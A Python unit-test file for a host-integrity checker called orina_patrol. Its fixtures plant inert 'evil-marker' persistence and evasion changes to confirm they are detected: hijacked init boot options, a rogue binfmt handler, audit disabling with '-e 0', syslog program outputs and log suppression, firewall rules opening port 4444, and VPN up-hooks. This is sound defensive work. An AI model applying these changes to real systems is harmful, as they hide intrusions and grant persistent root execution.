                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in (
                    "R-ORINA-TMPFILES-SYSUSERS-NEW",
                    "R-ORINA-TMPFILES-SYSUSERS-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_boot_hooks_unregistered(self):
        # initramfs hook 追加・dracut 設定行追加・
        # kernel-install プラグイン追加は再生成時 root 実行
        # として boundary。登録済みだけ、実行権限の無い
        # スクリプト、控え、コメント追加、減った分、登録が
        # 無い旧 baseline は沈黙する。FIFO は UNKNOWN、
        # 名前・中身は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            hooks = os.path.join(
                root, "etc", "initramfs-tools", "hooks")
            dracut_d = os.path.join(root, "etc", "dracut.conf.d")
            plugins = os.path.join(
                root, "etc", "kernel", "install.d")
            for directory in (hooks, dracut_d, plugins):
                os.makedirs(directory)
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump(
                        {"known_sources": [],
                         "known_fingerprints": [],
                         "known_boot_hooks": hashes}, f)

            def put(directory, name, text, executable=False):
                path = os.path.join(directory, name)
                pathlib.Path(path).write_text(
                    text, encoding="utf-8")
                if executable:
                    os.chmod(path, 0o755)
                return path

            known = put(hooks, "known", "#!/bin/sh\ntrue\n",
                        executable=True)
            put(dracut_d, "known.conf", 'hostonly="yes"\n')
            check = orina_patrol.check_boot_hooks
            write_baseline(guardian.boot_hooks_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            put(hooks, "inactive", "#!/bin/sh\ntrue\n")
            put(hooks, "evil-marker.bak", "#!/bin/sh\ntrue\n",
                executable=True)
            put(dracut_d, "known.conf",
                '# evil-marker\nhostonly="yes"\n')
            self.assertEqual(check(baseline_path, root), [])
            put(hooks, "evil-marker", "#!/bin/sh\ntrue\n",
                executable=True)
            put(dracut_d, "evil-marker.conf",
                'install_items+=" /tmp/evil-marker "\n')
            put(plugins, "evil-marker.install",
                "#!/bin/sh\ntrue\n", executable=True)
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-BOOT-HOOKS-NEW"])
            self.assertEqual(findings[0].count, 3)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(os.path.join(hooks, "evil-marker"))
            os.remove(os.path.join(dracut_d, "evil-marker.conf"))
            os.remove(os.path.join(
                plugins, "evil-marker.install"))
            self.assertEqual(check(baseline_path, root), [])
            os.remove(known)
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(hooks, "fifo"))
            os.chmod(os.path.join(hooks, "fifo"), 0o755)
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-BOOT-HOOKS-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in (
                    "R-ORINA-BOOT-HOOKS-NEW",
                    "R-ORINA-BOOT-HOOKS-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_boot_loader_unregistered(self):
        # grub.d スクリプト追加・/etc/default/grub 行追加・
        # systemd-boot エントリ追加は grub-mkconfig 時 root
        # 実行・次回起動の差し替えとして boundary。登録済み
        # だけ、実行権限の無いスクリプト、控え、コメント
        # 追加、減った分、登録が無い旧 baseline は沈黙する。
        # FIFO は UNKNOWN、名前・中身は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            grub_d = os.path.join(root, "etc", "grub.d")
            default_grub = os.path.join(
                root, "etc", "default", "grub")
            entries = os.path.join(
                root, "boot", "loader", "entries")
            for directory in (grub_d,
                              os.path.dirname(default_grub),
                              entries):
                os.makedirs(directory)
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump(
                        {"known_sources": [],
                         "known_fingerprints": [],
                         "known_boot_loader": hashes}, f)

            def put(directory, name, text, executable=False):
                path = os.path.join(directory, name)
                pathlib.Path(path).write_text(
                    text, encoding="utf-8")
                if executable:
                    os.chmod(path, 0o755)
                return path

            known = put(grub_d, "40_custom",
                        "#!/bin/sh\ntrue\n", executable=True)
            pathlib.Path(default_grub).write_text(
                "GRUB_TIMEOUT=5\n", encoding="utf-8")
            put(entries, "known.conf",
                "title Known\noptions root=/dev/sda1\n")
            check = orina_patrol.check_boot_loader
            write_baseline(guardian.boot_loader_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            put(grub_d, "README", "not a script\n")
            put(grub_d, "evil-marker.bak", "#!/bin/sh\ntrue\n",
                executable=True)
            pathlib.Path(default_grub).write_text(
                "# evil-marker\nGRUB_TIMEOUT=5\n",
                encoding="utf-8")
            self.assertEqual(check(baseline_path, root), [])
            put(grub_d, "evil-marker", "#!/bin/sh\ntrue\n",
                executable=True)
            pathlib.Path(default_grub).write_text(
                "GRUB_TIMEOUT=5\n"
                'GRUB_CMDLINE_LINUX="init=/tmp/evil-marker"\n',
                encoding="utf-8")
            put(entries, "evil-marker.conf",
                "title Evil\noptions init=/tmp/evil-marker\n")
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-BOOT-LOADER-NEW"])
            self.assertEqual(findings[0].count, 4)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(os.path.join(grub_d, "evil-marker"))
            pathlib.Path(default_grub).write_text(
                "GRUB_TIMEOUT=5\n", encoding="utf-8")
            os.remove(os.path.join(entries, "evil-marker.conf"))
            self.assertEqual(check(baseline_path, root), [])
            os.remove(known)
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(grub_d, "fifo"))
            os.chmod(os.path.join(grub_d, "fifo"), 0o755)
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-BOOT-LOADER-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in (
                    "R-ORINA-BOOT-LOADER-NEW",
                    "R-ORINA-BOOT-LOADER-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)


    def test_motd_scripts_unregistered(self):
        # update-motd.d への実行スクリプト追加・既存書き換えは
        # ログイン時 root 実行として boundary。登録済みだけ、
        # 実行権限の無いもの、run-parts 命名規則に合わない
        # 名前 (ドット入り等)、減った分、登録が無い旧
        # baseline は沈黙する。FIFO は UNKNOWN、名前・中身は
        # 所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            motd_d = os.path.join(root, "etc", "update-motd.d")
            os.makedirs(motd_d)
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump(
                        {"known_sources": [],
                         "known_fingerprints": [],
                         "known_motd_scripts": hashes}, f)

            def put(name, text, executable=False):
                path = os.path.join(motd_d, name)
                pathlib.Path(path).write_text(
                    text, encoding="utf-8")
                if executable:
                    os.chmod(path, 0o755)
                return path

            known = put("10-help-text", "#!/bin/sh\ntrue\n",
                        executable=True)
            check = orina_patrol.check_motd_scripts
            write_baseline(guardian.motd_scripts_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            put("README", "not a script\n")
            put("evil-marker.sh", "#!/bin/sh\ntrue\n",
                executable=True)
            self.assertEqual(check(baseline_path, root), [])
            put("99-evil-marker", "#!/bin/sh\ntrue\n",
                executable=True)
            pathlib.Path(known).write_text(
                "#!/bin/sh\ntrue # evil-marker\n",
                encoding="utf-8")
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-MOTD-SCRIPTS-NEW"])
            self.assertEqual(findings[0].count, 2)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(os.path.join(motd_d, "99-evil-marker"))
            pathlib.Path(known).write_text(
                "#!/bin/sh\ntrue\n", encoding="utf-8")
            self.assertEqual(check(baseline_path, root), [])
            os.remove(known)
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(motd_d, "50-fifo"))
            os.chmod(os.path.join(motd_d, "50-fifo"), 0o755)
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-MOTD-SCRIPTS-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in (
                    "R-ORINA-MOTD-SCRIPTS-NEW",
                    "R-ORINA-MOTD-SCRIPTS-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)


    def test_binfmt_config_unregistered(self):
        # binfmt.d へのインタプリタ登録行追加・既存書き換えは
        # 実行時インタプリタ起動として boundary。登録済み
        # だけ、コメント追加、.conf でないファイル、同名で
        # 覆われた低い側、減った分、登録が無い旧 baseline
        # は沈黙する。FIFO は UNKNOWN、名前・中身は所見へ
        # 残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            etc_d = os.path.join(root, "etc", "binfmt.d")
            run_d = os.path.join(root, "run", "binfmt.d")
            os.makedirs(etc_d)
            os.makedirs(run_d)
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump(
                        {"known_sources": [],
                         "known_fingerprints": [],
                         "known_binfmt_config": hashes}, f)

            def put(directory, name, text):
                path = os.path.join(directory, name)
                pathlib.Path(path).write_text(
                    text, encoding="utf-8")
                return path

            known = put(
                etc_d, "qemu.conf",
                ":qemu-x86_64:M::\\x7fELF::/usr/bin/qemu:\n")
            put(run_d, "qemu.conf",
                ":evil-marker:M::MZ::/tmp/evil-marker:\n")
            check = orina_patrol.check_binfmt_config
            write_baseline(guardian.binfmt_config_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            put(etc_d, "notes.txt",
                ":evil-marker:M::MZ::/tmp/evil-marker:\n")
            pathlib.Path(known).write_text(
                "# comment\n"
                ":qemu-x86_64:M::\\x7fELF::/usr/bin/qemu:\n",
                encoding="utf-8")
            self.assertEqual(check(baseline_path, root), [])
            put(etc_d, "evil-marker.conf",
                ":evil-marker:M::MZ::/tmp/evil-marker:\n")
            pathlib.Path(known).write_text(
                ":qemu-x86_64:M::\\x7fELF::/tmp/evil-marker:\n",
                encoding="utf-8")
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-BINFMT-CONFIG-NEW"])
            self.assertEqual(findings[0].count, 2)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(os.path.join(etc_d, "evil-marker.conf"))
            pathlib.Path(known).write_text(
                ":qemu-x86_64:M::\\x7fELF::/usr/bin/qemu:\n",
                encoding="utf-8")
            self.assertEqual(check(baseline_path, root), [])
            os.remove(known)
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-BINFMT-CONFIG-NEW"])
            self.assertEqual(findings[0].count, 1)
            os.remove(os.path.join(run_d, "qemu.conf"))
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(etc_d, "50-fifo.conf"))
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-BINFMT-CONFIG-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in (
                    "R-ORINA-BINFMT-CONFIG-NEW",
                    "R-ORINA-BINFMT-CONFIG-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)


    def test_scheduled_jobs_unregistered(self):
        # at ジョブ追加・incron 行書き換えは予約実行として
        # boundary。登録済みだけ、.SEQ、incron コメント追加、
        # 減った分、登録が無い旧 baseline は沈黙する。
        # FIFO は UNKNOWN、名前・中身は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            at_d = os.path.join(root, "var", "spool", "cron", "atjobs")
            inc_d = os.path.join(root, "etc", "incron.d")
            os.makedirs(at_d); os.makedirs(inc_d)
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w", encoding="utf-8") as f:
                    json.dump({"known_sources": [], "known_fingerprints": [],
                               "known_scheduled_jobs": hashes}, f)
            def put(directory, name, text):
                path = os.path.join(directory, name)
                pathlib.Path(path).write_text(text, encoding="utf-8")
                return path
            job = put(at_d, "a00001", "echo hi\n")
            put(at_d, ".SEQ", "2")
            table = put(inc_d, "tab", "# c\n/tmp IN_MODIFY /bin/true\n")
            check = orina_patrol.check_scheduled_jobs
            write_baseline(guardian.scheduled_jobs_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            put(at_d, ".SEQ", "3")
            pathlib.Path(table).write_text("# changed\n/tmp IN_MODIFY /bin/true\n", encoding="utf-8")
            self.assertEqual(check(baseline_path, root), [])
            put(at_d, "a00002", "evil-marker\n")
            pathlib.Path(table).write_text("/tmp IN_MODIFY /tmp/evil-marker\n", encoding="utf-8")
            findings = check(baseline_path, root)
            self.assertEqual([f.rule_id for f in findings], ["R-ORINA-SCHEDULED-JOBS-NEW"])
            self.assertEqual(findings[0].count, 2)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(os.path.join(at_d, "a00002"))
            pathlib.Path(table).write_text("/tmp IN_MODIFY /bin/true\n", encoding="utf-8")
            self.assertEqual(check(baseline_path, root), [])
            os.remove(job)
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(check(baseline_path, os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(at_d, "a00003"))
            findings = check(baseline_path, root)
            self.assertEqual([f.rule_id for f in findings], ["R-ORINA-SCHEDULED-JOBS-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])

    def test_launchd_jobs_unregistered(self):
        # macOS LaunchAgents/Daemons への plist 追加・
        # ProgramArguments 書き換えはログイン・起動実行と
        # して boundary。登録済みだけ、.plist 以外、減った
        # 分、登録が無い旧 baseline は沈黙する。FIFO は
        # UNKNOWN、名前・中身は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            user_d = os.path.join(
                root, "home", "Library", "LaunchAgents")
            daemon_d = os.path.join(
                root, "Library", "LaunchDaemons")
            os.makedirs(user_d); os.makedirs(daemon_d)
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w", encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_launchd_jobs": hashes}, f)
            def put(directory, name, text):
                path = os.path.join(directory, name)
                pathlib.Path(path).write_text(
                    text, encoding="utf-8")
                return path
            agent = put(user_d, "local.example.plist",
                        "<plist><string>/bin/true</string></plist>\n")
            put(user_d, "README.txt", "note\n")
            check = orina_patrol.check_launchd_jobs
            write_baseline(guardian.launchd_jobs_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            put(user_d, "README.txt", "changed\n")
            self.assertEqual(check(baseline_path, root), [])
            put(daemon_d, "local.evil.plist", "evil-marker\n")
            pathlib.Path(agent).write_text(
                "<plist><string>/tmp/evil</string></plist>\n",
                encoding="utf-8")
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-LAUNCHD-JOBS-NEW"])
            self.assertEqual(findings[0].count, 2)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(os.path.join(daemon_d, "local.evil.plist"))
            pathlib.Path(agent).write_text(
                "<plist><string>/bin/true</string></plist>\n",
                encoding="utf-8")
            self.assertEqual(check(baseline_path, root), [])
            os.remove(agent)
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(user_d, "local.fifo.plist"))
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-LAUNCHD-JOBS-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in ("R-ORINA-LAUNCHD-JOBS-NEW",
                            "R-ORINA-LAUNCHD-JOBS-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)


    def test_audit_config_unregistered(self):
        # audit ルールへの無効化・除外行追加と audisp
        # プラグイン追加は監査の穴・root 実行として
        # boundary。登録済みだけ、コメント、拾われない
        # 拡張子、減った分、登録が無い旧 baseline は
        # 沈黙する。FIFO は UNKNOWN、名前・中身は所見へ
        # 残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            rules_d = os.path.join(
                root, "etc", "audit", "rules.d")
            plugins_d = os.path.join(
                root, "etc", "audisp", "plugins.d")
            os.makedirs(rules_d); os.makedirs(plugins_d)
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w", encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_audit_config": hashes}, f)
            def put(directory, name, text):
                path = os.path.join(directory, name)
                pathlib.Path(path).write_text(
                    text, encoding="utf-8")
                return path
            rules = put(rules_d, "audit.rules",
                        "# note\n-w /etc/passwd -p wa\n")
            put(rules_d, "README.txt", "note\n")
            check = orina_patrol.check_audit_config
            write_baseline(guardian.audit_config_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            put(rules_d, "audit.rules",
                "# changed\n-w /etc/passwd -p wa\n")
            put(rules_d, "README.txt", "changed\n")
            self.assertEqual(check(baseline_path, root), [])
            put(rules_d, "evil.rules", "-e 0\n")
            put(plugins_d, "evil.conf",
                "active = yes\npath = /tmp/evil-marker\n")
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-AUDIT-CONFIG-NEW"])
            self.assertEqual(findings[0].count, 3)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(os.path.join(rules_d, "evil.rules"))
            os.remove(os.path.join(plugins_d, "evil.conf"))
            self.assertEqual(check(baseline_path, root), [])
            os.remove(rules)
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(rules_d, "fifo.rules"))
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-AUDIT-CONFIG-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in ("R-ORINA-AUDIT-CONFIG-NEW",
                            "R-ORINA-AUDIT-CONFIG-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)


    def test_syslog_config_unregistered(self):
        # rsyslog.d へのプログラム実行・抑止行追加と
        # syslog-ng の program() 宛先追加は boundary。
        # 登録済みだけ、コメント、拾われない拡張子、減った分、
        # 登録が無い旧 baseline は沈黙する。FIFO は UNKNOWN、
        # 名前・中身は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            rsyslog_d = os.path.join(root, "etc", "rsyslog.d")
            syslogng_d = os.path.join(
                root, "etc", "syslog-ng", "conf.d")
            os.makedirs(rsyslog_d); os.makedirs(syslogng_d)
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w", encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_syslog_config": hashes}, f)
            def put(directory, name, text):
                path = os.path.join(directory, name)
                pathlib.Path(path).write_text(
                    text, encoding="utf-8")
                return path
            main = put(os.path.join(root, "etc"), "rsyslog.conf",
                       "# note\nmodule(load=\"imuxsock\")\n")
            put(rsyslog_d, "50-default.conf",
                "*.* -/var/log/syslog\n")
            put(rsyslog_d, "README.txt", "note\n")
            check = orina_patrol.check_syslog_config
            write_baseline(guardian.syslog_config_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            put(os.path.join(root, "etc"), "rsyslog.conf",
                "# changed\nmodule(load=\"imuxsock\")\n")
            put(rsyslog_d, "README.txt", "changed\n")
            self.assertEqual(check(baseline_path, root), [])
            put(rsyslog_d, "evil.conf",
                "auth.* :omprog:/tmp/evil-marker\n"
                "authpriv.* ~\n")
            put(syslogng_d, "evil.conf",
                "destination d_evil { program(\"/tmp/evil\"); };\n")
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-SYSLOG-CONFIG-NEW"])
            self.assertEqual(findings[0].count, 3)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(os.path.join(rsyslog_d, "evil.conf"))
            os.remove(os.path.join(syslogng_d, "evil.conf"))
            self.assertEqual(check(baseline_path, root), [])
            os.remove(main)
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(rsyslog_d, "fifo.conf"))
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-SYSLOG-CONFIG-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in ("R-ORINA-SYSLOG-CONFIG-NEW",
                            "R-ORINA-SYSLOG-CONFIG-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)


    def test_firewall_config_unregistered(self):
        # nftables への許可ルール追加、ufw user.rules 書き換え、
        # firewalld ゾーンへの service 追加は boundary。
        # 登録済みだけ、コメント (XML 複数行含む)、拾われない
        # 拡張子、減った分、登録が無い旧 baseline は沈黙する。
        # FIFO は UNKNOWN、名前・中身は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            ufw = os.path.join(root, "etc", "ufw")
            zones = os.path.join(
                root, "etc", "firewalld", "zones")
            os.makedirs(ufw); os.makedirs(zones)
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w", encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_firewall_config": hashes}, f)
            def put(directory, name, text):
                path = os.path.join(directory, name)
                pathlib.Path(path).write_text(
                    text, encoding="utf-8")
                return path
            main = put(os.path.join(root, "etc"), "nftables.conf",
                       "# note\ntable inet filter { }\n")
            put(ufw, "user.rules",
                "*filter\n-A ufw-user-input -j RETURN\nCOMMIT\n")
            put(zones, "public.xml",
                '<?xml version="1.0"?>\n<!-- note\nmore -->\n'
                "<zone>\n</zone>\n")
            put(zones, "README.txt", "note\n")
            check = orina_patrol.check_firewall_config
            write_baseline(guardian.firewall_config_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            put(os.path.join(root, "etc"), "nftables.conf",
                "# changed\ntable inet filter { }\n")
            put(zones, "public.xml",
                '<?xml version="1.0"?>\n<!-- changed\nmore -->\n'
                "<zone>\n</zone>\n")
            put(zones, "README.txt", "changed\n")
            self.assertEqual(check(baseline_path, root), [])
            put(os.path.join(root, "etc"), "nftables.conf",
                "# changed\ntable inet filter { }\n"
                "tcp dport 4444 accept # evil-marker\n")
            put(ufw, "user.rules",
                "*filter\n-A ufw-user-input -j RETURN\n"
                "-A ufw-user-input -p tcp --dport 4444 "
                "-j ACCEPT\nCOMMIT\n")
            put(zones, "public.xml",
                '<?xml version="1.0"?>\n<!-- changed\nmore -->\n'
                '<zone>\n<service name="evil-marker"/>\n'
                "</zone>\n")
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-FIREWALL-CONFIG-NEW"])
            # 位置も材料のため、途中に足すと後続行 (COMMIT・
            # 閉じタグ) の位置ずれ分も未登録として数える
            self.assertEqual(findings[0].count, 5)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            put(os.path.join(root, "etc"), "nftables.conf",
                "# changed\ntable inet filter { }\n")
            put(ufw, "user.rules",
                "*filter\n-A ufw-user-input -j RETURN\nCOMMIT\n")
            put(zones, "public.xml",
                '<?xml version="1.0"?>\n<!-- changed\nmore -->\n'
                "<zone>\n</zone>\n")
            self.assertEqual(check(baseline_path, root), [])
            os.remove(main)
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(zones, "fifo.xml"))
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-FIREWALL-CONFIG-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in ("R-ORINA-FIREWALL-CONFIG-NEW",
                            "R-ORINA-FIREWALL-CONFIG-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)


    def test_vpn_config_unregistered(self):
        # WireGuard PostUp 追加、OpenVPN up 追加、strongSwan
        # updown 書き換えは boundary。登録済みだけ、コメント、
        # 鍵・秘密の行、埋め込みブロック、拾われない拡張子、
        # 減った分、登録が無い旧 baseline は沈黙する。
        # FIFO は UNKNOWN、名前・中身は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            wg = os.path.join(root, "etc", "wireguard")
            ovpn = os.path.join(root, "etc", "openvpn", "client")
            os.makedirs(wg); os.makedirs(ovpn)
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w", encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_vpn_config": hashes}, f)
            def put(directory, name, text):
                path = os.path.join(directory, name)
                pathlib.Path(path).write_text(
                    text, encoding="utf-8")
                return path
            main = put(wg, "wg0.conf",
                       "[Interface]\nPrivateKey = aaaa\n"
                       "Address = 10.0.0.2/32\n[Peer]\n"
                       "PublicKey = bbbb\n"
                       "AllowedIPs = 10.0.0.0/24\n")
            put(ovpn, "client.conf",
                "client\nremote vpn.example 1194\n"
                "<key>\nsecret-body\n</key>\n")
            put(os.path.join(root, "etc"), "ipsec.conf",
                "conn base\n    updown=/bin/true\n")
            put(wg, "README.txt", "note\n")
            check = orina_patrol.check_vpn_config
            write_baseline(guardian.vpn_config_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            put(wg, "wg0.conf",
                "# changed\n[Interface]\n"
                "PrivateKey = cccc\n"
                "Address = 10.0.0.2/32\n[Peer]\n"
                "PublicKey = dddd\n"
                "AllowedIPs = 10.0.0.0/24\n")
            put(ovpn, "client.conf",
                "; changed\nclient\n"
                "remote vpn.example 1194\n"
                "<key>\nother-secret\n</key>\n")
            put(wg, "README.txt", "changed\n")
            self.assertEqual(check(baseline_path, root), [])
            put(wg, "wg0.conf",
                "[Interface]\nAddress = 10.0.0.2/32\n"
                "PostUp = evil-marker\n[Peer]\n"
                "AllowedIPs = 10.0.0.0/24\n")
            put(ovpn, "client.conf",
                "client\nremote vpn.example 1194\n"
                "up evil-marker\n")
            put(os.path.join(root, "etc"), "ipsec.conf",
                "conn base\n    updown=evil-marker\n")
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-VPN-CONFIG-NEW"])
            # PostUp 追加で後続2行の位置もずれ、up 追加と
            # updown 書き換えを合わせて5件
            self.assertEqual(findings[0].count, 5)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(main)
            put(ovpn, "client.conf",
                "client\nremote vpn.example 1194\n")
            put(os.path.join(root, "etc"), "ipsec.conf",
                "conn base\n    updown=/bin/true\n")
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(wg, "fifo.conf"))
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-VPN-CONFIG-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in ("R-ORINA-VPN-CONFIG-NEW",
                            "R-ORINA-VPN-CONFIG-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)


